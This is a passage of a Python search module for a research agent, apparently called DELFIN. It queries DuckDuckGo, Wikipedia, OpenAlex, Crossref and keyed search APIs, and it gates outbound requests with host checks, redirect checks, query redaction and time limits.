            "snippet": snippet.strip()[:300], "source": "wikipedia"})
    return hits


def _wikipedia_search(query: str, max_results: int, timeout_s: int,
                      accounting: dict | None = None) -> list[dict] | None:
    """Wikipedia articles for *query* (no key): full text in the English
    and the German Wikipedia, then title prefixes.

    ``None`` when every lookup failed and *accounting* was given."""
    failed = False
    for lang in ("en", "de"):
        hits = _wikipedia_fulltext(query, lang, max_results, timeout_s, accounting)
        if hits is None:
            failed = True
            continue
        if hits:
            return hits
    # The title lookup is the last resort and always asked: a failed full-text
    # search must not hide it. Only when it found nothing too is the failure
    # of the full-text lookups the answer.
    titles = _wikipedia_titles(query, max_results, timeout_s)
    if failed and not titles and accounting is not None:
        return None
    return titles


#: Words a narrowed query leaves out: they find everything or nothing.
_FILLER = frozenset("""
the and for with from that this what which who how why when where about into
der die das den dem des ein eine einer eines und oder mit von für fuer über
ueber wie was wer warum wann wo ist sind auf aus bei zum zur im in an zu
erzähl erzaehl mir mich bitte tell me please explain erklär erklaer
hallo hello
""".split())


def _narrower(query: str) -> list[str]:
    """Shorter versions of *query* to try when it finds nothing: its first
    three content words, then its first one. A question written out in full
    ("Chemotion ELN elektronisches Laborbuch open source KIT ...") matches
    no keyless index as a whole; its leading terms usually name the thing."""
    words = [w for w in re.findall(r"[\w.+-]+", query)
             if len(w) > 2 and w.lower() not in _FILLER]
    out: list[str] = []
    for n in (3, 1):
        cand = " ".join(words[:n])
        if cand and cand.lower() != query.strip().lower() and cand not in out:
            out.append(cand)
    return out


def _wikipedia_titles(query: str, max_results: int, timeout_s: int) -> list[dict]:
    """Article titles and links from Wikipedia's opensearch (no key)."""
    try:
        url = "https://en.wikipedia.org/w/api.php?" + urllib.parse.urlencode({
            "action": "opensearch", "search": query,
            "limit": max(1, min(int(max_results), 10)), "format": "json"})
        t = _request_timeout(timeout_s)
        if t is None:
            return []
        body = _fetch_bytes(url, t)[0]
        data = json.loads(body.decode("utf-8", errors="replace"))
        titles, descs, links = data[1], data[2], data[3]
    except Exception:  # best-effort: one source of the same chain
        return []
    hits: list[dict] = []
    for title, desc, link in zip(titles, descs, links):
        if title and str(link).startswith(("http://", "https://")):
            hits.append({"title": str(title), "url": str(link),
                         "snippet": str(desc or "")[:300], "source": "wikipedia"})
    return hits


def _ddg_instant_answer(query: str, timeout_s: int) -> list[dict]:
    """Fallback search via the DuckDuckGo Instant Answer JSON API.

    A real API (not HTML scraping), so it still works where the ``/html/``
    endpoint is blocked by anti-bot 202 challenges (e.g. datacenter IPs).
    Returns result-shaped dicts from the entity Abstract + RelatedTopics —
    strong for factual / chemistry-entity queries (Wikipedia-sourced).
    Best-effort: any failure returns ``[]``.
    """
    url = "https://api.duckduckgo.com/?" + urllib.parse.urlencode({
        "q": query, "format": "json", "no_html": 1, "skip_disambig": 1,
    })
    if _check_url(url):
        return []
    t = _request_timeout(timeout_s)
    if t is None:
        return []
    try:
        body, _ctype = _fetch_bytes(url, t)
        data = json.loads(body.decode("utf-8", errors="replace"))
    except Exception:  # best-effort: the docstring promises an empty answer
        return []
    out: list[dict] = []
    abstract = (data.get("AbstractText") or "").strip()
    if abstract:
        out.append({
            "title": (data.get("Heading") or query).strip(),
            "url": data.get("AbstractURL") or "",
            "snippet": abstract[:300],
        })
    for topic in (data.get("RelatedTopics") or []):
        if not isinstance(topic, dict):
            continue
        # RelatedTopics may nest a category's items under "Topics".
        items = topic.get("Topics") if "Topics" in topic else [topic]
        for it in items:
            if not isinstance(it, dict):
                continue
            t = (it.get("Text") or "").strip()
            u = it.get("FirstURL") or ""
            if t and u.startswith(("http://", "https://")):
                out.append({"title": t[:80], "url": u, "snippet": t[:300]})
    return out


_RESET_ATTEMPTS = 3


# ---------------------------------------------------------------------------
# Keyed engines: a real search index when the user has a key for one.
# ---------------------------------------------------------------------------
#
# DuckDuckGo's HTML endpoint is scraped and challenged; OpenAlex and
# Wikipedia are indexes, not the web. With a key the agent searches the way
# an assistant with a search API does. Keys come from the credential store
# (env var or ~/.delfin credential file): GOOGLE_CSE_API_KEY + GOOGLE_CSE_CX
# for Google's Custom Search JSON API, BRAVE_SEARCH_API_KEY for Brave
# Search. Absent keys cost nothing; a failing keyed engine falls through to
# the keyless chain and is named in the error.

def _credential(name: str) -> str:
    """One credential, by NAME, through the shared reader.

    A thin call and not a copy: this wrapper exists so the tests and the
    engines below name one seam, and the reading itself is
    :func:`delfin.agent.credential_read.read_credential`. Best effort by
    contract -- it decides which keyed engine runs, not whether a request
    may leave; the egress gate runs regardless. ``env_fallback`` keeps this
    call site's own answer to a broken store: it has always read the
    environment rather than fail.
    """
    from .credential_read import read_credential
    return read_credential(name, strip=True, env_fallback=True)


def _google_cse_search(query: str, max_results: int, timeout_s: int) -> list[dict]:
    from .keyed_search import json_hits
    key, cx = _credential("GOOGLE_CSE_API_KEY"), _credential("GOOGLE_CSE_CX")
    if not key or not cx:
        return []
    url = ("https://www.googleapis.com/customsearch/v1?"
           + urllib.parse.urlencode({"key": key, "cx": cx, "q": query,
                                     "num": max(1, min(int(max_results), 10))}))
    return json_hits("google", url, timeout_s, _fetch_bytes,
                      rows_of="items",
                      link_fields=("link",), text_fields=("title", "snippet"),
                      limit=max_results)


def _brave_search(query: str, max_results: int, timeout_s: int) -> list[dict]:
    from .keyed_search import json_hits
    key = _credential("BRAVE_SEARCH_API_KEY")
    if not key:
        return []
    url = ("https://api.search.brave.com/res/v1/web/search?"
           + urllib.parse.urlencode({"q": query, "count": max(1, min(int(max_results), 20))}))
    # The key travels as a header here and as a query parameter for Google --
    # the one difference the shared reader cannot normalise, so it is passed.
    return json_hits("brave", url, timeout_s, _fetch_bytes,
                      rows_of="web.results",
                      link_fields=("url",), text_fields=("title", "description"),
                      limit=max_results,
                      headers={"Accept": "application/json",
                               "X-Subscription-Token": key})


_KEYED_ENGINES = (("google", _google_cse_search), ("brave", _brave_search))


def keyed_engines_configured() -> list[str]:
    """Which keyed engines have a key here, by name.

    Restored in the combined tree. Two branches judged this name on the
    same day and both were right on their own branch: one measured it
    unreached and deleted it as test-only, the other mounted it in
    ``_keyed_search`` below. Together the deletion loses -- a production
    caller exists now, so the name is reached and removing it removes
    something that is used. Caught by the F821 check over the merged
    tree, which is the only place the contradiction is visible.
    """
    out = []
    if _credential("GOOGLE_CSE_API_KEY") and _credential("GOOGLE_CSE_CX"):
        out.append("google")
    if _credential("BRAVE_SEARCH_API_KEY"):
        out.append("brave")
    return out


def _keyed_search(query: str, max_results: int, timeout_s: int) -> tuple[list[dict], str, str]:
    """(hits, source, error) from the first keyed engine that answers."""
    error = ""
    configured = keyed_engines_configured()
    for name, fn in _KEYED_ENGINES:
        if name not in configured:
            continue
        t = _request_timeout(timeout_s)
        if t is None:
            break
        try:
            hits = fn(query, max_results, t)
        except Exception as exc:
            error = f"{name}: {type(exc).__name__}: {str(exc)[:80]}"
            continue
        if hits:
            return hits, name, ""
    return [], "", error


def _is_connection_reset(exc: BaseException) -> bool:
    """A connection the peer reset, however the platform spells it."""
    reason = getattr(exc, "reason", exc)
    if isinstance(reason, ConnectionResetError):
        return True
    text = str(reason).lower()
    return "connection reset" in text or "errno 104" in text or "econnreset" in text


def _throttled_source_note() -> str:
    """Which earlier-question source is currently skipping itself, and why.

    A spent Stack Exchange quota or its ``backoff`` makes the site stop
    answering, and until now that was indistinguishable from "no results":
    the refusal blamed only DuckDuckGo (measured 2026-12-05, a recorded
    ``throttle_violation`` answer left the caller with the anti-bot wording
    and nothing about the index that had actually been throttled). The
    keyless API allows 300 requests a day per address, and on a cluster login
    node that address is shared, so this is other people's usage as often as
    the person's own.
    """
    try:
        from . import search_sources as _ss
    except Exception:  # best-effort: no Stack Exchange pause line in the refusal text; the search result is unchanged
        return ""
    try:
        paused = _ss.stack_exchange_paused()
    except Exception:  # best-effort: no Stack Exchange pause line in the refusal text; the search result is unchanged
        return ""
    if not paused:
        return ""
    return (f" Stack Exchange was not asked: {paused} (its keyless API allows "
            "300 requests a day per address, and a cluster login node shares "
            "one). It is asked again once the backoff has passed.")


def _declared_fetch(url: str, timeout_s: float, sources=None):
    """A search source's one way out: the declared-host check, then the fetch.

    The host list existed but nothing consulted it, so a CREST question was
    answered by fetching ``crest-lab.github.io`` -- a host on no list -- while
    ``raw.githubusercontent.com`` sat on the list unreached (measured
    2026-12-05). This is the layer that runs: ``_gather_and_rank`` and
    ``_manual_hits`` hand this function to every source they start, so a new
    source reaches nothing until its host is in ``search_hosts()``.

    A refused URL raises, and the caller's per-source ``except`` turns that
    into "this source found nothing" -- the same shape as any other failed
    fetch, with the reason carried in the exception for a caller that looks.
    This refuses an address BEFORE the fetch, so an undeclared host costs no
    socket and no DNS lookup. Every redirect hop is held to the same list:
    the fetch runs with ``REDIRECT_GATE`` set to the declared-host check (and
    to any gate a caller set around it), so a 3xx from a declared host to any
    other host is refused in ``_GuardedRedirectHandler`` -- the one hop check
    -- instead of followed (review 2026-12-06: api.stackexchange.com ->
    evil.example was followed).
    """
    if sources is None:
        from . import search_sources as sources
    why = sources.undeclared_host_reason(url)
    if why:
        raise urllib.error.URLError(f"refused an undeclared search host: {why}")
    outer = REDIRECT_GATE.get()

    def _hop(target):
        return sources.undeclared_host_reason(target) or (
            outer(target) if outer is not None else None)

    token = REDIRECT_GATE.set(_hop)
    try:
        if url.endswith(("searchindex.js", "search-data.json")):
            return _fetch_index(url, timeout_s)
        return _fetch_bytes(url, timeout_s)
    finally:
        REDIRECT_GATE.reset(token)


def _failure_kind(exc: BaseException) -> str:
    """The kind of a failed request, from the ONE definition of it.

    ``search_sources._failure_kind`` already decides what may be said
    about a failure -- the kind, never the message, which can carry a
    host or a path. This module reports failures too, so it reuses that
    rule instead of writing a second, weaker one.
    """
    from . import search_sources as _ss
    return _ss._failure_kind(exc)


def _index_source(name: str, accounting: dict, ask):
    """Ask one index, naming it in *accounting* whether it answered or failed.

    A source that was started is in ``sources_asked``; one that raised -- or
    answered ``None``, which is how the indexes here say "I could not be read"
    when they are given the accounting -- is in ``sources_failed`` under its
    own name and by KIND, never by echoing the exception, whose text can carry
    a host or a path. The failure is then an empty hit list, so the chain
    continues as it always has.
    """
    accounting.setdefault("sources_asked", []).append(name)
    try:
        found = ask()
    except Exception as exc:
        accounting.setdefault("sources_failed", {})[name] = _failure_kind(exc)
        return []
    if found is None:
        # The reader already named the kind it saw; record the name here so a
        # reader that returned None without a reason still reads as failed.
        accounting.setdefault("sources_failed", {}).setdefault(
            name, "no answer")
        return []
    return found


def _gather_and_rank(query: str, max_results: int, timeout_s: int):
    """Every keyless source for the whole *query* at once: the ones of
    ``search_sources`` and the two indexes. Returns (ranked hits, the kinds
    of source joined by "+", (papers, articles), the accounting). When the new
    sources found nothing, the hits are [] and the two indexes' own answers
    come back for the step that has always handled them (their order and their
    narrowing).

    The accounting is ``sources_asked`` (every source started) and
    ``sources_failed`` ({source: kind}); it is what ``web_search`` reports, so
    a source that could not be reached is named instead of reading as "the
    literature has nothing".

    DELFIN's own documentation is added here, read from the local checkout:
    a question about DELFIN's CONTROL keys or OCCUPIER must not need a
    network at all, and OpenAlex's papers about DFT were no answer to it.
    """
    from . import search_sources as _ss

    def fetch(url, t):
        return _declared_fetch(url, t, _ss)

    always: list[dict] = []
    if set(_ss.terms(query)) & _ss.DELFIN_KEYS:
        local = _ss.local_docs_search(query, max_results)
        if local:
            always.append(("docs:delfin", local))
    # The two indexes are general sources, so they are told what
    # ``public_query`` allows and not the question: they were among the five
    # that received a compound name and a batch number whole (2026-12-06).
    # The local documentation above is read from disk and is not narrowed.
    public = _ss.public_query(query)
    # What the sources say about themselves is collected here, because this is
    # where every source is started: a source that raised and one that found
    # nothing are the same empty list otherwise.
    accounting: dict = {}
    extra = {"openalex": lambda t: _index_source(
                 "openalex", accounting,
                 lambda: _openalex_search(public, max_results, timeout_s,
                                          accounting)),
             "wikipedia": lambda t: [{**h, "source": "wikipedia"} for h in
                                     _index_source(
                                         "wikipedia", accounting,
                                         lambda: _wikipedia_search(
                                             public, max_results, timeout_s,
                                             accounting))]}
    found = _ss.gather(query, fetch, lambda: _request_timeout(timeout_s),
                       max_results, extra=extra, always=always,
                       metadata=accounting)
    papers = found.pop("openalex", [])
    articles = found.pop("wikipedia", [])
    pool = [h for hits in found.values() for h in hits]
    if not pool:
        return [], "", (papers, articles), accounting
    ranked = _ss.rank(query, pool + articles + papers, max_results)
    kinds: list[str] = []
    for h in ranked:
        k = str(h.get("source", "")).split(":", 1)[0]
        if k and k not in kinds:
            kinds.append(k)
    return ranked, "+".join(kinds), (papers, articles), accounting


def _manual_hits(query: str, timeout_s: int,
                 accounting: dict | None = None) -> list[dict]:
    """The manual of the program *query* names, asked even if a web engine
    answered; [] when the question names none of them.

    Measured 2026-12-05: ``_gather_and_rank`` ran only when DuckDuckGo (and
    every keyed engine) returned nothing, so on a host where the web search
    works, "ORCA %tddft nroots" never reached the ORCA manual -- it was
    answered from the result list of a general engine, which ranks the
    manual's changelog above its keyword page.

    Only the named program's OWN documentation is read here -- one host, one
    index -- and the other sources are left to the path that always asked
    them; a merge that fanned out to six hosts would spend the search's one
    time limit on a question that was already answered.

    Every fetch of the merge draws on the search's ONE time limit, like every
    other request of the chain. It used to pass ``timeout_s`` straight on, so
    each named manual got a fresh full timeout and the limit of the whole
    call broke exactly where a general engine had already answered: with
    every index server sleeping, "ORCA xtb crest censo conformer keywords"
    took 3.00 s at ``timeout_s=1`` (limit 2 s) and about 45 s at the default
    15 s. Measured 2026-12-05 through ``web_search``.
    """
    from . import search_sources as _ss

    def fetch(url, t):
        # What is left of the search's limit, not the per-request timeout the
        # manual helpers offer: ``t`` is the full ``timeout_s`` at this point,
        # which is what made each manual a fresh budget of its own.
        left = _request_timeout(timeout_s)
        if left is None:
            # Nothing is left: the request is not sent. The manual helpers
            # treat an exception as "this manual did not answer", which is
            # what happened -- not as a different kind of failure.
            raise TimeoutError(
                "the search's time limit is spent before " + url)
        # The declared-host check runs on the request that is about to be sent,
        # so it is handed what the limit leaves -- not ``t``, which the check
        # would then pass on as a whole fresh budget of its own.
        return _declared_fetch(url, left, _ss)

    qterms = set(_ss.terms(query))
    hits: list[dict] = []
    if qterms & _ss.DELFIN_KEYS:
        hits.extend(_ss.local_docs_search(query, 2))
    for label, base, keys in _ss.DOCS:
        if not qterms & keys:
            continue
        if label.startswith("CREST"):
            ask = lambda t=timeout_s: _ss.crest_docs_search(query, fetch, t, 2)
        elif label.startswith("CENSO"):
            continue          # same Sphinx index as the xtb docs, asked below
        else:
            ask = lambda t=timeout_s, label=label, base=base: _ss.docs_search(
                query, label, base, fetch, t, 2)
        # A manual that could not be read is a source that could not be
        # asked, and it is NAMED as one rather than disappearing into an
        # empty hit list.
        try:
            found = ask() or []
        except Exception as exc:
            if accounting is not None:
                accounting.setdefault("sources_asked", []).append(label)
                accounting.setdefault("sources_failed", {})[label] = (
                    _ss._failure_kind(exc))
            continue
        if accounting is not None:
            accounting.setdefault("sources_asked", []).append(label)
        hits.extend(found)
    return _ss.rank(query, hits, 3)


def _merge_manuals(query: str, hits: list[dict], timeout_s: int,
                   accounting: dict | None = None) -> list[dict]:
    """*hits* with the manual of the program the question names, merged in.

    Nothing happens when no docs hit is in the list AND the question names a
    program DELFIN drives; when the fallback path above already asked the
    manual, its hit is in the list and nothing is asked twice.
    """
    from . import search_sources as _ss

    if not hits or any(str(h.get("source", "")).startswith("docs") for h in hits):
        return hits
    if not set(_ss.terms(query)) & _ss.TOOL_WORDS:
        return hits
    try:
        manual = _manual_hits(query, timeout_s, accounting)
    except Exception:
        manual = []
    if not manual:
        return hits
    merged = list(hits)
    seen = {str(h.get("url") or "").split("#")[0] for h in merged}
    for hit in manual[:2]:
        base = str(hit.get("url") or "").split("#")[0]
        if base and base not in seen:
            # Appended, not inserted: what the engine answered keeps its own
            # order and its lead (a keyed engine's first hit is the contract
            # test_a_search_can_use_a_real_engine pins). The manual is added
            # because it was missing entirely, not to outrank the answer.
            merged.append(hit)
            seen.add(base)
    # At most two manual hits are added; the length is the caller's to cap.
    return merged




def _doi_answer(query: str, doi: str) -> dict:
    """Answer a DOI question from the resolver instead of from a search.

    ``source_apis.verify_doi`` is DELFIN's one DOI resolver (Crossref). A
    DOI-shaped question gets that one document -- not a general index's guess
    at what the words mean. Nothing is sent anywhere except the DOI itself,
    which the person typed.

    The resolver is held to the same declared-host list as every search
    source (``search_sources.search_hosts``): its host is checked before the
    request and every redirect hop is checked against the list, so a DOI
    lookup is not a second way out. A failure is reported by its kind only:
    an exception's text can carry a path or a host, and it would reach the
    model and the transcript unredacted.
    """
    from . import search_sources as _ss
    from .source_apis import _CROSSREF_HOST, verify_doi
    why = _ss.undeclared_host_reason(f"https://{_CROSSREF_HOST}/works/")
    if why:
        return {"query": query, "doi": doi, "results": [], "result_count": 0,
                "error": f"the DOI resolver was not asked: {why}"}
    outer = REDIRECT_GATE.get()

    def _hop(target):
        return _ss.undeclared_host_reason(target) or (
            outer(target) if outer is not None else None)

    token = REDIRECT_GATE.set(_hop)
    try:
        rec = verify_doi(doi)
    except Exception as exc:  # the resolver failing is reported, never papered over
        return {"query": query, "doi": doi, "results": [], "result_count": 0,
                "error": ("the DOI resolver could not be reached "
                          f"({type(exc).__name__})")}
    finally:
        REDIRECT_GATE.reset(token)
    status = str(rec.get("status") or "")
    if status != "ok":
        return {"query": query, "doi": doi, "source": "crossref",
                "results": [], "result_count": 0,
                "error": (f"the DOI {doi} could not be resolved "
                          f"({status or 'no answer'}); no search source was "
                          "asked, because none of the question is public "
                          "text a general index could use.")}
    title = str(rec.get("title") or doi)
    venue = str(rec.get("journal") or "")
    year = rec.get("year") or ""
    snippet = ", ".join(x for x in (venue, str(year)) if x)
    hit = {"title": title, "url": "https://doi.org/" + doi,
           "snippet": snippet[:300], "source": "crossref"}
    # The resolver already parsed Crossref's issued date-parts; the year was
    # folded into the snippet and nowhere else.
    if str(year).strip():
        hit["date"] = str(year).strip()
    return {"query": query, "doi": doi, "source": "crossref",
            "results": [hit], "result_count": 1}


#: REMOVED 2026-12-07 (rework 2 of #1099): ``_url_answer`` lived here. It
#: answered a bare-URL question by calling ``web_fetch`` itself, which put a
#: URL from a ``web_search`` call outside the egress host decision that
#: refuses the same host for ``web_fetch``. A search now names the gated tool
#: instead, so nothing calls this and it is gone rather than left as a second
#: route to a page.


def _ss_accounting(accounting: dict) -> dict:
    """The ``sources_asked`` / ``sources_failed`` fields for an answer.

    Sent only when something was asked, so an answer from the general engine
    alone keeps the shape it has always had. An empty ``sources_failed`` is
    omitted rather than sent as ``{}``: a question about who failed is
    answered by the key being absent when nobody did.

    A source that was STARTED and could not answer is listed in both, which is
    the point of having two lists: "it was asked" and "it did not answer" are
    different facts, and ``COULD_NOT_CHECK`` needs the second to be said out
    loud instead of reading as "nothing there".
    """
    if not accounting:
        return {}
    out: dict = {}
    asked = list(accounting.get("sources_asked") or [])
    if asked:
        out["sources_asked"] = asked
    failed = dict(accounting.get("sources_failed") or {})
    if failed:
        out["sources_failed"] = failed
    return out


def _merged_manuals(query: str, hits: list[dict], timeout_s: int,
                    accounting: dict | None = None) -> dict:
    """The result fields a caller gets when the manual is merged in.

    Empty when nothing was merged, so the shape of the answer is the one it
    has always been in that case.
    """
    merged = _merge_manuals(query, hits, timeout_s, accounting)
    if merged is hits:
        return {}
    return {"results": merged, "result_count": len(merged)}


@_within_one_time_limit
def web_search(query: str, *, max_results: int = 8,
               timeout_s: int = _DEFAULT_TIMEOUT_S) -> dict:
    """DuckDuckGo search: HTML result list, with an Instant-Answer fallback
    when the HTML endpoint returns nothing (e.g. blocked by a 202 anomaly).

    Each request waits at most ``timeout_s``, and the whole call -- every
    engine, retry and shorter query -- ends within ``2 * timeout_s``
    (``_SEARCH_LIMIT_FACTOR``): what was found by then is returned, and the
    result says the search stopped at its time limit."""
    if not query.strip():
        return {"error": "query must be non-empty"}
    _why = outbound_secret_reason(query)
    if _why:
        return {"error": f"refused to send this search query: {_why}. "
                         "Nothing was sent to any search engine."}
    # A repeated query is answered from the cache: 0 requests sent. What was
    # stored is deep-copied, so a caller that edits the result list (a model
    # trimming or reordering it) cannot change what the next caller is served.
    key = (query, max_results)
    with _CACHE_LOCK:
        hit = _QUERY_CACHE.get(key)
        if hit and hit[0] > time.monotonic():
            return {**copy.deepcopy(hit[1]), "cached": True}
        if hit:
            del _QUERY_CACHE[key]
    # What the general engines may be told: the question with the shape of
    # private text removed (``search_sources.public_query``). One decision,
    # taken once, used by every source in this chain -- DuckDuckGo below,
    # OpenAlex and Wikipedia in the fallbacks, the keyed engines, and the
    # sources ``search_sources.gather`` starts. The result the caller holds
    # and the cache key stay the question the person asked.
    from . import search_sources as _sources
    try:
        public = _sources.public_query(query)
    except _sources.RedactionFailed:
        # A redaction step that could not run is not "this question is clean":
        # nothing is sent, and the reason says which fault it is. Before this,
        # an ``except Exception: pass`` inside the identity pass left the
        # question unredacted and sent it anyway (item 4 of the rework).
        return {"query": query, "results": [], "result_count": 0,
                "error": _sources.REDACTION_FAILED_REASON}
    # Nothing public survived redaction. A source asked with ``q=''`` answers
    # EVERYTHING (measured 2026-12-07: ``q=`` and ``search=`` went to six
    # hosts for "DX-4471", and OpenAlex's arbitrary first work came back as
    # the answer). Two questions have a real answer instead:
    #   * a DOI is a lookup, not a search -- the resolver knows that one
    #     document, and asking it leaks nothing the person did not type;
    #   * anything else has no public text left, and that is said plainly.
    if not public.strip():
        # A DOI is the one private-shaped token with a public answer. Asking
        # the resolver tells nobody anything the person did not type, and it
        # answers the actual question -- unlike the arbitrary first work an
        # index returns for ``search=''``.
        doi = _sources.doi_subject(query)
        if doi:
            return _doi_answer(query, doi)
        # A bare URL has a source of its own -- the page it names -- but it is
        # reached through ``web_fetch``, which owns the egress host decision,
        # the private-address refusal and the payload check. This function
        # used to fetch it here, so the SAME URL was refused as a
        # ``web_fetch`` call and fetched as a ``web_search`` query in the same
        # turn (measured 2026-12-07). A search sends nothing and names the tool
        # that takes the decision.
        bare = query.strip()
        if bare.lower().startswith(("http://", "https://")):
            return {"query": query, "results": [], "result_count": 0,
                    "error": ("this is a URL, and a search does not fetch one: "
                              "the page's host is a decision the gated tool "
                              "takes, so call web_fetch with the URL instead. "
                              "Nothing was sent to any search source.")}
        return {"query": query, "results": [], "result_count": 0,
                "error": ("nothing public was left to send: every word of "
                          "this question is a private shape (a path, a host, "
                          "an identifier or a quotation), so no search source "
                          "was asked. Ask with the scientific words -- the "
                          "method, the material, the error message -- and "
                          "leave out file names, host names and sample codes.")}
    if _sources.is_doi_announcement(public):
        # "doi 10.1021/…" keeps the word "doi": what survives is how a DOI is
        # ANNOUNCED, not public text a general index could use.
        doi = _sources.doi_subject(query)
        if doi:
            return _doi_answer(query, doi)
    #: What ``_gather_and_rank`` and the manual merge reported about the
    #: sources they started; empty when only the general engine was asked.
    accounting: dict = {}
    keyed_hits, keyed_source, keyed_error = _keyed_search(public, max_results, timeout_s)
    if keyed_hits:
        return {"query": query, "results": keyed_hits, "source": keyed_source,
                # A keyed engine answers from the whole web; when the question
                # names a program DELFIN drives, its manual is merged in.
                **_merged_manuals(query, keyed_hits, timeout_s, accounting),
                **_ss_accounting(accounting)}
    # A configured engine that FAILED is news: the person's key is wrong,
    # expired or rate-limited, and until now nobody was told. The string
    # was built here and read by nothing (measured 2026-11-22: the only
    # mention of ``keyed_error`` in this file was its own assignment), so
    # a broken key looked exactly like a search with no hits. It is
    # appended to whatever the fallback reports, and only when the
    # fallback also fails -- a search that succeeds without the keyed
    # engine needs no apology.
    keyed_note = (f" The configured search engine was tried first and "
                  f"failed: {keyed_error}." if keyed_error else "")
    encoded = urllib.parse.urlencode({"q": public})
    url = f"https://duckduckgo.com/html/?{encoded}"
    err = _check_url(url)
    if err:
        # The engine is unreachable -- but the question may be one DELFIN
        # answers from its own checkout, which needs no network at all.
        # Returning here (measured 2026-12-05, a host with no resolver: the
        # reply was the resolver's error and nothing else) hid a source
        # that was readable the whole time, so the failure is carried to the
        # reply instead of ending the search.
        hits, gathered, whole, accounting = _gather_and_rank(
            query, max_results, timeout_s)
        if hits:
            return {"query": query, "results": hits,
                    "result_count": len(hits),
                    "source": gathered or "offline",
                    **_ss_accounting(accounting),
                    "note": f"The web search engine was not reachable ({err}); "
                            "these results were read locally."}
        return {"error": err}
    # This host's slot in the one shared rate limiter (source_apis), the
    # same one the federated search waits on -- not a second limiter.
    try:
        from . import source_apis
        source_apis._rate_limit("duckduckgo.com")
    except Exception:  # best-effort: the shared rate limiter could not wait; the request goes out unthrottled, never unchecked
        pass
    # The search endpoint resets the connection now and then -- two of
    # three calls in a field session and one of two from the office
    # network, in the same minute (2026-09-11). A reset is not an
    # answer, so it is tried again, twice, before it is reported as one.
    _attempts = 0
    while True:
        _attempts += 1
        _t = _request_timeout(timeout_s)
        if _t is None:
            return {"error": "network error: the search reached its time "
                             f"limit of {_SEARCH_BUDGET.get().limit_s:g} s "
                             f"before the search engine answered{keyed_note}"}
        try:
            # Tolerate a two-value _fetch_bytes: the parameter is new, and a
            # replacement that predates it (a test double, a patched build)
            # must not turn into "search failed". Status 0 then means "not
            # known", which is deliberately NOT evidence of anything below.
            try:
                _fetched = _fetch_bytes(url, _t, want_status=True)
            except TypeError:
                _fetched = _fetch_bytes(url, _t)
            body = _fetched[0]
            status = int(_fetched[2]) if len(_fetched) > 2 else 0
            break
        except urllib.error.HTTPError as exc:
            return {"error": f"HTTP {exc.code}: {exc.reason}{keyed_note}"}
        except urllib.error.URLError as exc:
            if _is_connection_reset(exc) and _attempts < _RESET_ATTEMPTS:
                time.sleep(0.5 * _attempts)
                continue
            suffix = (f" (after {_attempts} attempts)" if _attempts > 1 else "")
            return {"error": f"network error: {exc.reason}{suffix}{keyed_note}"}
        except Exception as exc:
            return {"error": f"search failed: {exc}{keyed_note}"}

    text = body.decode("utf-8", errors="replace")
    # DDG HTML markup: each result is in a <div class="result__body">
    # block with <a class="result__a" href="..."> for the title and
    # <a class="result__snippet"> for the description. We use a loose
    # regex so minor markup churn doesn't break the parse.
    pattern = re.compile(
        r'<a[^>]+class="[^"]*result__a[^"]*"[^>]+href="([^"]+)"[^>]*>'
        r'(.*?)</a>'
        r'.*?<a[^>]+class="[^"]*result__snippet[^"]*"[^>]*>'
        r'(.*?)</a>',
        re.DOTALL | re.IGNORECASE,
    )
    hits: list[dict] = []
    for href, title_html, snippet_html in pattern.findall(text):
        # DDG wraps result URLs through their tracker ?uddg=... — unwrap.
        url_clean = href
        if href.startswith("//duckduckgo.com/l/?") or href.startswith("/l/?"):
            qs = urllib.parse.urlparse(href).query
            params = urllib.parse.parse_qs(qs)
            if "uddg" in params:
                url_clean = urllib.parse.unquote(params["uddg"][0])
        title_clean = _html.unescape(re.sub(r"<[^>]+>", "", title_html)).strip()
        snippet_clean = _html.unescape(
            re.sub(r"<[^>]+>", "", snippet_html)
        ).strip()
        if title_clean and url_clean.startswith(("http://", "https://")):
            hits.append({
                "title": title_clean,
                "url": url_clean,
                "snippet": snippet_clean[:300],
            })
        if len(hits) >= max_results:
            break

    source = "duckduckgo-html"
    narrowed = ""
    whole = None
    accounting: dict = {}
    if not hits:
        ia = _ddg_instant_answer(public, timeout_s)
        if ia:
            hits = ia[:max_results]
            source = "duckduckgo-instant-answer"
    if hits:
        # The web engine answered, but a question about a program DELFIN
        # drives is answered better by that program's own manual: the manual
        # is merged in rather than left for the fallback that no longer runs.
        extra_fields = _merged_manuals(query, hits, timeout_s, accounting)
        if extra_fields:
            hits = extra_fields["results"]
            source = source + "+docs" if "docs" not in source else source
    if not hits:
        # A person whose search engine refuses goes to the program's manual
        # and to what others asked before (search_sources): asked together
        # with OpenAlex and Wikipedia, and what they all found is ordered by
        # how much of the question each hit names. Only when none of it
        # names anything does the narrowing below begin.
        hits, gathered, whole, gathered_accounting = _gather_and_rank(
            query, max_results, timeout_s)
        if gathered_accounting:
            accounting = gathered_accounting
        source = gathered or source
    if not hits:
        # A second and a third backend, keyless and answering from here
        # and from the cluster while DuckDuckGo challenged every query
        # (2026-09-11, HTTP 202 on all three of its endpoints). OpenAlex
        # is the scholarly index a scientific question wants first;
        # Wikipedia's opensearch covers names and concepts. Each result
        # says which index it came from.
        #
        # A long question finds nothing in either as a whole (Pi,
        # 2026-12-04: "Chemotion ELN elektronisches Laborbuch open source
        # KIT ..." -> no result, and the person got "search unavailable").
        # Then its leading terms are tried, and the result says so. Every
        # request draws on the search's one time limit (_request_timeout):
        # once it is spent, no index is asked again.
        for attempt in [public, *_narrower(public)]:
            # Both indexes, articles first: OpenAlex alone answers an
            # everyday question with whatever papers share a word ("Was ist
            # eine Glovebox" -> two syntheses, Pi 2026-12-04), Wikipedia
            # alone has no papers for a scientific one.
            if attempt == public and whole is not None:
                papers, articles = whole          # asked already, at once
            else:
                papers = _index_source(
                    "openalex", accounting,
                    lambda: _openalex_search(attempt, max_results, timeout_s,
                                             accounting))
                articles = _index_source(
                    "wikipedia", accounting,
                    lambda: _wikipedia_search(attempt, max_results, timeout_s,
                                              accounting))
            if papers and articles:
                take = max(1, (max_results + 1) // 2)
                hits = (articles[:take] + papers)[:max_results]
                source = "wikipedia+openalex"
            elif papers or articles:
                hits = (papers or articles)[:max_results]
                source = "openalex" if papers else "wikipedia"
            if hits:
                # Against the text that was sent, not the question: every
                # attempt is public text, so comparing it to the question
                # called any redaction (and a double space) a narrowing, and
                # the note said "Nothing matched the whole query" about a
                # search whose first, whole attempt had answered.
                if attempt != public:
                    narrowed = attempt
                break

    _said_empty = any(
        phrase in text.lower() for phrase in
        ("no results found", "keine ergebnisse", "no results for"))
    _budget = _SEARCH_BUDGET.get()
    limit_note = (
        f" The search stopped at its time limit of {_budget.limit_s:g} s, so "
